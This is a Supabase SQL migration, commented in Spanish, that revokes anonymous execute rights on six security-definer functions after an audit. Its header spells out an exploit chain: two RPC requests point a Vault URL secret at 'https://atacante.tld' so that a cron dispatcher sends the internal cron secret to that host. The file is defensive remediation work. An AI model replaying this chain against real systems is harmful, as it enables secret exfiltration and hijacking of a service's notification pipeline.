-- =============================================================================
-- T-163 · Cerrar las 6 RPC `security definer` invocables sin sesión
-- =============================================================================
-- Hallazgo A2 de la auditoría de integridad, ESCALADO a crítico durante la
-- implementación: el censo de ACL efectivos en producción encontró 6 funciones,
-- no 3, y una de ellas encadena en una exfiltración de secreto.
--
-- CAUSA RAÍZ, y es la lección que hay que llevarse: en Supabase
-- `revoke ... from public` NO alcanza. El proyecto corre
-- `ALTER DEFAULT PRIVILEGES ... GRANT EXECUTE ON FUNCTIONS TO anon, authenticated`,
-- que otorga grants NOMINALES a esos dos roles. Revocar de PUBLIC no los toca.
-- Por eso `set_cron_vault_secret` decía en su propio comentario "Restringido a
-- service_role", tenía su `revoke ... from public`, y seguía siendo invocable
-- por `anon`. Un lint de "¿tiene revoke?" no lo caza: hay que exigir que el
-- revoke NOMBRE a `anon`. Esa regla se suma en este mismo ticket a
-- scripts/lint-migrations.mjs.
--
-- ESTADO EN PROD ANTES DE ESTA MIGRACIÓN (pg_proc.proacl; `=X` = PUBLIC):
--   process_pending_reminders()        =X | anon | authenticated   sin revoke
--   process_pending_billing_dunning()  =X | anon | authenticated   sin revoke
--   process_dunning_recovery()         =X | anon | authenticated   sin revoke
--   process_epp_weekly_summary()            anon                   revoke sin `anon`
--   process_subscription_churn()            anon                   revoke sin `anon`
--   set_cron_vault_secret(text,text)        anon | authenticated   revoke sin `anon`
--
-- LA CADENA CRÍTICA (explotable con SOLO la anon key pública, que viaja en el
-- bundle del cliente por diseño):
--   1. set_cron_vault_secret tiene un allowlist de 2 nombres, y uno es
--      `cron_dispatch_base_url`.
--   2. process_pending_reminders lee ese secret de Vault y arma
--      `v_endpoint := v_base_url || '/api/calendar/dispatch-reminder'`.
--   3. Hace `net.http_post(url := v_endpoint, headers := jsonb_build_object(
--      'X-Internal-Cron-Secret', v_secret))` — con el secret adentro del header.
--   4. Ambas son anon-invocables.
--   ⇒ POST /rest/v1/rpc/set_cron_vault_secret {"secret_name":"cron_dispatch_base_url",
--     "new_value":"https://atacante.tld"} + POST /rest/v1/rpc/process_pending_reminders
--     ⇒ el INTERNAL_CRON_SECRET sale hacia un host arbitrario, y el pipeline de
--     notificaciones entero queda redirigido.
--   Ese secreto es el que protege los 4 endpoints /api/cron/* y dispatch-reminder.
--
-- POR QUÉ NO SE ROMPE NADA: los 5 jobs de pg_cron corren como `postgres`
-- (verificado en `cron.job.username`), que es el owner de las funciones y
-- conserva EXECUTE siempre. `service_role` se re-otorga explícito abajo — lo
-- usan los tests de integración y la rotación programática.
--
-- ALCANCE DELIBERADO: solo estas 6. El censo encontró 45 funciones más con ACL
-- permisiva, pero TODAS devuelven `trigger`: PostgREST no las expone en /rpc/ y
-- Postgres rechaza invocarlas directo ("trigger functions can only be called as
-- triggers"). Revocarlas sería ruido sin cambiar la superficie real.
-- =============================================================================

set lock_timeout = '1s';
set statement_timeout = '5s';

-- 1. Dispatcher de recordatorios (el eslabón que hace el net.http_post).
revoke all on function public.process_pending_reminders()
  from public, anon, authenticated;
grant execute on function public.process_pending_reminders() to service_role;

-- 2. Dunning diario.
revoke all on function public.process_pending_billing_dunning()
  from public, anon, authenticated;
grant execute on function public.process_pending_billing_dunning() to service_role;

-- 3. Watchdog de recovery cada 15'.
revoke all on function public.process_dunning_recovery()
  from public, anon, authenticated;
grant execute on function public.process_dunning_recovery() to service_role;

-- 4. Resumen semanal EPP — su revoke original decía `from public, authenticated`
--    y omitía `anon`, así que el grant nominal de anon sobrevivió.
revoke all on function public.process_epp_weekly_summary()
  from public, anon, authenticated;
grant execute on function public.process_epp_weekly_summary() to service_role;

-- 5. Churn reaper — mismo caso que el anterior.
revoke all on function public.process_subscription_churn()
  from public, anon, authenticated;
grant execute on function public.process_subscription_churn() to service_role;

-- 6. Escritura a Vault. El eslabón que convierte esto en exfiltración.
revoke all on function public.set_cron_vault_secret(text, text)
  from public, anon, authenticated;
grant execute on function public.set_cron_vault_secret(text, text) to service_role;

comment on function public.set_cron_vault_secret(text, text) is
  'T-031 (hardening T-163): actualizar secrets cron de Vault desde service-role. '
  'Allowlist de 2 nombres. El revoke original decía `from public` y NO quitaba el '
  'grant nominal que Supabase le da a anon → era invocable sin sesión, y junto con '
  'process_pending_reminders permitía redirigir el net.http_post y exfiltrar el '
  'INTERNAL_CRON_SECRET. Todo revoke sobre security definer debe nombrar anon.';
